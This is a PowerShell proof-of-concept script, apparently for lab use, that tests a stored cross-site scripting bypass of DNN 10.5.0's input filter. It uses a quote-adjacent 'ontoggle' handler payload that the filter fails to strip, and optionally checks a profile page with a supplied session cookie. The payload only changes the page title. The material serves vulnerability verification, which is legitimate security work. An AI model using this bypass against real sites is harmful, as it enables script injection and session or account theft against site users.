# OWN LAB ONLY. DNN 10.5.0 InputFilter quote-adjacent handler bypass check.
# Harmless marker only: payload sets document.title, no exfil, no persistence beyond lab profile field you set yourself.
param(
  [string]$ProfileUrl = "",          # e.g. http://localhost/dnn/Activity-Feed/My-Profile (lab user profile view)
  [string]$CookieHeader = ""         # lab session cookie header value, supplied by operator, never hardcode real creds
)
$ErrorActionPreference = "Stop"

# --- Local replication of PortalSecurity.FilterStrings regexes (10.5.0) ---
$danger = [regex]::new('(<[^>]*?)\s+on.*?\=([''"]*)[\s\S]*?(\2)( *)([^>]*?>)', 'IgnoreCase,Singleline')
$content = [regex]::new('on.*?\=([''"]*)[\s\S]*?(\1)( *)', 'IgnoreCase,Singleline')
$handlers = "onerror onload onfocus onblur onclick ondblclick onchange onselect onsubmit onreset onkeydown onkeyup onkeypress onmousedown onmousemove onmouseout onmouseover onmouseup onreadystatechange onfinish".Split(" ")
function Filter-Strings([string]$s) {
  foreach ($m in $danger.Matches($s)) { $s = $s.Replace($m.Value, $content.Replace($m.Value, "")) }
  foreach ($h in $handlers) { $s = [regex]::Replace($s, "\b$h\b", " ", 'IgnoreCase,Singleline') }
  $s = [regex]::Replace($s, "javascript:", " ", 'IgnoreCase,Singleline')
  $s = [regex]::Replace($s, "\balert\b(?:\s|&nbsp;)*\((?:\s|&nbsp;)*['""]?", " ", 'IgnoreCase,Singleline')
  $s = [regex]::Replace($s, "\beval\s*\*?\s*\(", " ", 'IgnoreCase,Singleline')
  return $s
}

$marker = "TRACKB-MARKER"
$positive = "<details open=`"x`"ontoggle=`"document.title='$marker'`">x</details>"   # quote-adjacent, handler not in list
$negative = "<details open ontoggle=`"document.title='$marker'`">x</details>"          # space-separated: DangerElementsRegex must strip it
$control  = "<img src=`"x`"onerror=`"document.title='$marker'`">"                       # listed handler: \bonerror\b must strip name

foreach ($t in @(@("POSITIVE quote-adjacent ontoggle", $positive), @("NEGATIVE space ontoggle", $negative), @("CONTROL quote-adjacent onerror", $control))) {
  $out = Filter-Strings $t[1]
  Write-Host "$($t[0]): survives=$($out.Contains('ontoggle') -or $out.Contains('onerror')) filtered=$out"
}
Write-Host "Expected: POSITIVE survives=True, NEGATIVE/CONTROL survives=False"

# --- Optional live-lab check: operator first sets the POSITIVE payload in a lab user's
#     text profile property (e.g. City) via the normal profile UI, then runs this. ---
if ($ProfileUrl) {
  $headers = @{}
  if ($CookieHeader) { $headers["Cookie"] = $CookieHeader }
  $resp = Invoke-WebRequest -Uri $ProfileUrl -Headers $headers -UseBasicParsing
  Write-Host "Profile page status=$($resp.StatusCode) payloadPresent=$($resp.Content.Contains('ontoggle')) markerPresent=$($resp.Content.Contains($marker))"
  Write-Host "PROVE: payload present unencoded in profile view HTML (browser title changes to $marker on render)."
  Write-Host "KILL: payload absent/encoded, or title unchanged in a real browser."
}
